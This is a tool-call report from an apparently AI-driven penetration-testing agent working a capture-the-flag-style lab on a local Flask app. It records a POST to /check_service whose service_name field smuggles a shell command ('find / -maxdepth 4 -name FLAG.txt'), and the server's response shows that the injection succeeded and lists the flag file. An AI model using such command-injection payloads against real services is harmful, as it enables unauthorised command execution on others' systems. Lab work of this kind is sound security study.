# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: 3MrRx6TEQdD7Vn6e4TuzyNARFqq
- **Identifier**: find_flag_file

## Parameters

### Parsed Parameters (YAML)

``````````yaml
body: '{"service_name": "-t\tcustom\tfind / -maxdepth 4 -name FLAG.txt"}'
concurrent: 5
delay-seconds: 0
form: {}
fuzztag: false
headers:
    Content-Type: application/json
https: auto
max-body-size: 4096
max-requests: 100
method: POST
query: {}
redirect-times: 3
runtime_id: 9b5f04a9-213e-421b-9a24-3a0d29993eae
timeout: 10
url: http://127.0.0.1:32864/check_service
variables: {}
``````````

## Execution Result Preview

``````````
RESULT:
{
  "artifact_error": null,
  "body_size": 197,
  "duration_ms": 104,
  "filter_reason": "",
  "filtered": false,
  "keyword": "",
  "keyword_match_count": 0,
  "redirect_count": 0,
  "regexp": "",
  "regexp_match_count": 0,
  "regexp_valid": true,
  "request_built": true,
  "request_completed": true,
  "request_sent": true,
  "response_received": true,
  "status_code": 200,
  "transport_error": null
}

OBSERVATIONS:
[info] request: POST http://127.0.0.1:32864/check_service
[info] request packet (301 bytes):
POST /check_service HTTP/1.1
Host: 127.0.0.1:32864
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 65

{"service_name": "-t\tcustom\tfind / -maxdepth 4 -name FLAG.txt"}
[info] response: HTTP/1.1 200 OK (body size: 197)
[info] response packet (363 bytes):
HTTP/1.1 200 OK
Server: Werkzeug/3.0.6 Python/3.8.20
Date: Fri, 04 Dec 2026 06:35:47 GMT
Content-Type: application/json
Connection: close
Content-Length: 197

{"service_name":"-t\tcustom\tfind / -maxdepth 4 -name FLAG.txt","status":".\n./Dockerfile\n./check_service.sh\n./app.py\n./requirements.txt\n./templates\n./templates/index.html\n./FLAG.txt\ntrue"}



ARTIFACT:
- combined: /home/djx/Agent/Graduation project/.yakit-profile/aispace/1487_session_20261204_9b5f0/task_react-http12700132864how_is_the_stat-3MrRK2fc/tool_calls/19_do_http_request_find_flag_file/combined_output.txt
- result: /home/djx/Agent/Graduation project/.yakit-profile/aispace/1487_session_20261204_9b5f0/task_react-http12700132864how_is_the_stat-3MrRK2fc/tool_calls/19_do_http_request_find_flag_file/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/Graduation project/.yakit-profile/aispace/1487_session_20261204_9b5f0/task_react-http12700132864how_is_the_stat-3MrRK2fc/tool_calls/19_do_http_request_find_flag_file/combined_output.txt)
- [Stdout](/home/djx/Agent/Graduation project/.yakit-profile/aispace/1487_session_20261204_9b5f0/task_react-http12700132864how_is_the_stat-3MrRK2fc/tool_calls/19_do_http_request_find_flag_file/stdout.txt)
- [Stderr](/home/djx/Agent/Graduation project/.yakit-profile/aispace/1487_session_20261204_9b5f0/task_react-http12700132864how_is_the_stat-3MrRK2fc/tool_calls/19_do_http_request_find_flag_file/stderr.txt)
- [Result](/home/djx/Agent/Graduation project/.yakit-profile/aispace/1487_session_20261204_9b5f0/task_react-http12700132864how_is_the_stat-3MrRK2fc/tool_calls/19_do_http_request_find_flag_file/result.json)
- [Manifest](/home/djx/Agent/Graduation project/.yakit-profile/aispace/1487_session_20261204_9b5f0/task_react-http12700132864how_is_the_stat-3MrRK2fc/tool_calls/19_do_http_request_find_flag_file/manifest.json)
